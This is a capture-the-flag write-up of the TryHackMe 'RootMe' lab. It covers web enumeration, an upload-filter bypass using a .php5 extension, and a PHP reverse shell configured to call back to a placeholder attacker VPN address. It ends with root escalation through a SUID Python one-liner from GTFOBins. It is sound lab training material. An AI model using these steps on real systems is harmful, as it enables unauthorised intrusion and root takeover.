# TryHackMe RootMe — Practical Write-up

> **Status:** Root access achieved  
> **Focus:** Web enumeration, upload validation, PHP reverse shell, Linux enumeration, and SUID privilege escalation  

---

![TryHackMe](https://img.shields.io/badge/TryHackMe-RootMe-red?style=flat-square&logo=tryhackme)
![Linux](https://img.shields.io/badge/OS-Linux-black?style=flat-square&logo=linux)
![Reverse Shell](https://img.shields.io/badge/Technique-Reverse%20Shell-orange?style=flat-square)
![SUID](https://img.shields.io/badge/Privilege%20Escalation-SUID-blue?style=flat-square)
![Root](https://img.shields.io/badge/Access-Root-success?style=flat-square)


## 1. Lab overview

The objective was to enumerate the target, identify an exposed web application, gain an initial shell, locate the user flag, and escalate privileges to root.

The lab machine was extremely slow during this run, so the practical took considerable effort and was completed close to the machine's time limit. Despite the performance issues, the exploitation path was completed successfully.

### Completed stages

- Web directory enumeration with Gobuster
- Discovery of the upload functionality
- Upload-filter bypass using an alternate PHP extension
- PHP reverse-shell execution
- Initial access as `www-data`
- User-flag path identified
- SUID binary enumeration
- Privilege escalation through a SUID-enabled Python binary
- Root access and root-flag retrieval

**Still pending:** PTY/TTY stabilization. The reverse shell worked, but it did not initially provide a proper interactive terminal.

---

## 2. Web enumeration

### 2.1 Nmap scan — recorded command and targeting correction

The recorded command was:

```bash
nmap -sC -sV 10.113.183.242
```

#### Command breakdown

| Part | Meaning |
|---|---|
| `nmap` | Starts the Nmap network scanner. |
| `-sC` | Runs Nmap's default NSE script set against discovered services. |
| `-sV` | Attempts service/version detection on discovered open ports. |
| `10.113.183.242` | The IP address supplied as the scan target. |

**Important targeting issue:** the terminal prompt showed the hostname `ip-10-113-183-242`, matching the IP passed to Nmap. This strongly suggests the scan was run against the attack machine itself, not the intended RootMe target.

The recorded Gobuster target and reverse-shell callback IP were different too. Therefore, this Nmap output must not be presented as verified target enumeration. On a future lab, verify the current target IP in TryHackMe before scanning. Target IPs can change after a machine restart.

### 2.2 Directory discovery with Gobuster

Command used:

```bash
gobuster dir -u http://<TARGET_IP> -w /usr/share/wordlists/dirb/common.txt
```

#### Command breakdown

| Part | Meaning |
|---|---|
| `gobuster` | Starts Gobuster, a directory and file discovery tool. |
| `dir` | Selects directory/file enumeration mode. |
| `-u` | Specifies the target URL. |
| `http://<TARGET_IP>` | The web server being enumerated. Replace the placeholder with the current target IP. |
| `-w` | Specifies the wordlist Gobuster will use. |
| `/usr/share/wordlists/dirb/common.txt` | A wordlist containing common directory and file names. |

Relevant recorded results:

```text
===============================================================
Gobuster
===============================================================
/css              (Status: 301)
/index.php        (Status: 200)
/js               (Status: 301)
/panel            (Status: 301)
/server-status    (Status: 403)
/uploads          (Status: 301)
===============================================================
```

#### Interpreting the HTTP status codes

| Status | Meaning | What it suggested here |
|---|---|---|
| `200` | OK | The requested resource was returned successfully. |
| `301` | Moved Permanently | The path redirects to another URL, often a trailing-slash version. |
| `403` | Forbidden | The server understood the request but refused access. |

The `/panel` path was investigated and exposed a file-upload interface. The `/uploads` path was also relevant because uploaded content could be accessed there.

---

## 3. Upload validation and PHP reverse shell

### 3.1 Reverse-shell source

The PHP reverse-shell script used in the lab came from Pentestmonkey:

- [Pentestmonkey PHP Reverse Shell — GitHub source](https://github.com/pentestmonkey/php-reverse-shell/blob/master/php-reverse-shell.php)

This is third-party code. In a real assessment, inspect the source before executing it and only use it in an authorised environment.

The callback settings in the script were changed to the attacker's reachable lab VPN address and the chosen listener port:

```php
$ip = '<ATTACKER_VPN_IP>';
$port = 4444;
```

| Setting | Purpose |
|---|---|
| `$ip` | The IP address the target should connect back to — normally the attacker's reachable VPN interface address in a TryHackMe VPN lab. |
| `$port` | The TCP port on which the attacker is listening. It must match the listener port. |

Do not put the target IP in `$ip`. Do not use `127.0.0.1` unless the listener is intentionally running on the target itself.

### 3.2 Upload extension behaviour

The application rejected the ordinary `.php` extension. The file extension was changed to `.php5`, and the application accepted the upload.

**Why this can happen:** an application may use an incomplete extension denylist or allowlist. A web server may also be configured to execute more than one PHP-related extension. Acceptance by the upload form alone does not guarantee execution; server-side handler configuration matters too.

The uploaded file was then opened through the application's upload path to trigger execution.

### 3.3 Start the Netcat listener

On the attacker machine:

```bash
nc -nvlp 4444
```

#### Command breakdown

| Part | Meaning |
|---|---|
| `nc` | Starts Netcat, a tool for TCP/UDP connections and listening. |
| `-n` | Disables DNS name resolution; use numeric addresses. |
| `-v` | Verbose mode; prints connection information. |
| `-l` | Listen for an incoming connection instead of initiating one. |
| `-p 4444` | Uses local port `4444` for the listener. |

The target-side reverse-shell script initiated the connection back to this listener.

Recorded output (host-specific details shortened):

```text
Listening on 0.0.0.0 4444
Connection received on 10.113.169.208 38508
Linux ip-10-113-169-208 5.15.0-139-generic #149~20.04.1-Ubuntu ...
...
uid=33(www-data) gid=33(www-data) groups=33(www-data)
/bin/sh: 0: can't access tty; job control turned off
$
```

#### Interpreting the output

- `Listening on 0.0.0.0 4444`: Netcat was listening on port `4444` on all local IPv4 interfaces.
- `Connection received on ...`: a remote host connected to the listener. The source address shown was `10.113.169.208`.
- `uid=33(www-data)`: the shell was running as the web-server account `www-data`.
- `can't access tty; job control turned off`: the shell did not have a proper controlling terminal, so normal interactive job-control behaviour was unavailable.

**Result:** reverse-shell access succeeded as `www-data`. This was initial access, not root access.

---

## 4. User-level enumeration

The filesystem was searched for the user flag:

```bash
find / -type f -name user.txt 2> /dev/null
```

#### Command breakdown

| Part | Meaning |
|---|---|
| `find` | Searches for files and directories. |
| `/` | Starts the search from the filesystem root, so it can look across mounted directories accessible to the process. |
| `-type f` | Matches regular files only. |
| `-name user.txt` | Matches entries whose filename is exactly `user.txt`. |
| `2>` | Redirects file descriptor 2, which is standard error. |
| `/dev/null` | Discards anything redirected to it. |

The search identified:

```text
/var/www/user.txt
```

The file was read during the lab. Its contents are intentionally omitted from this public write-up.

**Why redirect errors?** A low-privileged account may not have permission to inspect every directory. `find` can therefore print many permission errors. Redirecting standard error keeps the useful matching paths easier to read. It does not grant additional permissions or hide errors from standard output.

---

## 5. Privilege escalation — SUID enumeration

### 5.1 Correct SUID search command

The corrected command is:

```bash
find / -type f -user root -perm -4000 2>/dev/null
```

#### Command breakdown

| Part | Meaning |
|---|---|
| `find` | Searches the filesystem. |
| `/` | Begins at the filesystem root. |
| `-type f` | Restricts results to regular files. |
| `-user root` | Matches files owned by the user `root`. |
| `-perm -4000` | Matches files with the SUID permission bit set. The leading `4` represents the SUID special permission bit in octal notation. The leading `-` means the specified permission bits must all be present; other permission bits may also be set. |
| `2>/dev/null` | Sends standard error to `/dev/null`, suppressing errors such as permission-denied messages. |

An earlier attempt contained `find / type -f ...`, which is malformed: `type` is not the `find` predicate. The correct predicate is `-type f`.

### 5.2 Python binary identified

The lab enumeration identified `/usr/bin/python` as a SUID-enabled binary.

The file was inspected with:

```bash
ls -la /usr/bin/python
```

#### Command breakdown

| Part | Meaning |
|---|---|
| `ls` | Lists directory entries or file information. |
| `-l` | Long listing format, including permissions, owner, group, size, and timestamp. |
| `-a` | Includes hidden entries when listing a directory. For this exact file path, it does not materially change the result; `-l` is the useful option here. |
| `/usr/bin/python` | The specific executable being inspected. |

Recorded output:

```text
-rwsr-sr-x 1 root root 3665768 Aug  4 2020 /usr/bin/python
```

#### Understanding the permission string

```text
-rwsr-sr-x
```

| Segment | Meaning |
|---|---|
| `-` | Regular file. |
| `rws` | Owner permissions: read, write, execute, with SUID shown as `s` in the execute position. |
| `r-s` | Group permissions: read, no write, execute, with SGID shown as `s` in the execute position. |
| `r-x` | Other users: read and execute. |

The owner and group shown after the permission string were both `root`.

The key security issue was the SUID bit on a powerful interpreter. A SUID-root interpreter can allow commands or code to run with elevated effective privileges. This is a serious misconfiguration.

### 5.3 GTFOBins reference and technique

The SUID technique was based on the Python entry in GTFOBins:

- [GTFOBins — Python (SUID)](https://gtfobins.github.io/gtfobins/python/#suid)

Command used in the authorised lab:

```bash
python -c 'import os; os.execl("/bin/sh", "sh", "-p")'
```

#### Command breakdown

| Part | Meaning |
|---|---|
| `python` | Starts the Python interpreter. In this lab, the executable had the SUID bit set and was owned by root. |
| `-c` | Tells Python to execute the following string as Python code, rather than reading a script file. |
| `'...'` | Shell quotes keep the Python code together as one argument and prevent the local shell from interpreting its special characters. |
| `import os` | Imports Python's `os` module, which provides operating-system process functions. |
| `os.execl(...)` | Replaces the current process with the program specified by the first argument. |
| `"/bin/sh"` | The shell executable to start. |
| `"sh"` | The argument presented as the new process's `argv[0]`, conventionally the program name. |
| `"-p"` | An option to the shell requesting that it preserve the effective privilege level instead of dropping it in this context. |

Because the Python executable was SUID-root, the process could retain an effective UID of root. The `-p` option was important to prevent the spawned shell from dropping that elevated effective privilege.

The identity was then checked:

```bash
whoami
```

#### Command breakdown

| Part | Meaning |
|---|---|
| `whoami` | Prints the effective username associated with the current process credentials. |

Recorded result:

```text
root
```

This confirmed that the shell had root-level identity.

---

## 6. Root-level verification

After root access was obtained:

```bash
cd /root/
cat root.txt
```

#### Command breakdown

**`cd /root/`**

| Part | Meaning |
|---|---|
| `cd` | Changes the current working directory of the shell. |
| `/root/` | The root user's home directory. The leading `/` makes this an absolute path. |

**`cat root.txt`**

| Part | Meaning |
|---|---|
| `cat` | Reads and writes file contents to standard output. |
| `root.txt` | The file being read. Because the shell had changed into `/root/`, this relative path refers to `/root/root.txt`. |

The root flag file was read successfully. Its contents are intentionally redacted.

**Result:** root access and the root-flag retrieval step were completed.

---

## 7. IP-address mismatch — important correction

The recorded commands and output contained three different IP addresses:

| Where it appeared | IP address |
|---|---|
| Nmap target | `10.113.183.242` |
| Gobuster target | `10.10.177.208` |
| Reverse-shell connection source | `10.113.169.208` |

The Nmap terminal prompt showed the hostname `ip-10-113-183-242`, matching the IP passed to Nmap. This strongly suggests that the Nmap scan targeted the attack machine itself.

The reverse-shell callback reported a connection from `10.113.169.208`, while Gobuster used `10.10.177.208`. The recorded evidence does not establish that all three commands targeted the same host.

### Correct workflow next time

1. Read the currently assigned target IP from the TryHackMe room.
2. Separately identify the attack machine's VPN IP.
3. Run Nmap against the verified target IP.
4. Use the verified target IP for Gobuster and other target-side enumeration.
5. Configure the reverse-shell callback with the attacker's reachable VPN IP.
6. If the target machine is restarted, verify its IP again.

Do not use an old IP from notes without checking whether the lab machine has been restarted.

---

## 8. Shell stabilization — pending

The reverse shell initially displayed:

```text
/bin/sh: 0: can't access tty; job control turned off
```

This indicates that command execution worked but the session did not have a proper controlling terminal.

The following work remains:

- Spawn a pseudo-terminal (PTY).
- Suspend the local Netcat process at the correct point.
- Configure the local terminal mode and return Netcat to the foreground.
- Set the remote terminal type and dimensions.
- Verify the result using `tty` and `stty`.

This will be practised separately in Google Cloud Shell. It is not marked as completed in this write-up.

---

## 9. Final outcome

| Stage | Result |
|---|---|
| Nmap command recorded | Yes — target IP likely incorrect |
| Web directory enumeration | Completed |
| Upload functionality discovered | Completed |
| `.php` upload rejected | Observed |
| Alternate `.php5` extension accepted | Completed |
| PHP reverse shell | Successful |
| Initial access as `www-data` | Successful |
| User-flag path identified | Completed — value redacted |
| SUID enumeration | Completed |
| SUID Python identified | Completed |
| Privilege escalation to root | Successful |
| Root flag retrieval | Completed — value redacted |
| PTY/TTY stabilization | Pending |

### Key takeaways

1. Enumeration should guide exploitation; verify what each result actually proves.
2. Extension-based upload restrictions can be incomplete.
3. A reverse shell gives command execution, but does not necessarily provide a fully interactive terminal.
4. SUID permissions deserve careful attention during Linux privilege-escalation enumeration.
5. A SUID interpreter can be especially dangerous because it may execute code with the file owner's effective privileges.
6. Always distinguish the target IP from the attacker's VPN IP.
7. Document failed attempts and corrections accurately; they are part of the learning process.

**Lab status:** RootMe exploitation completed. PTY/TTY stabilization remains a separate follow-up exercise.
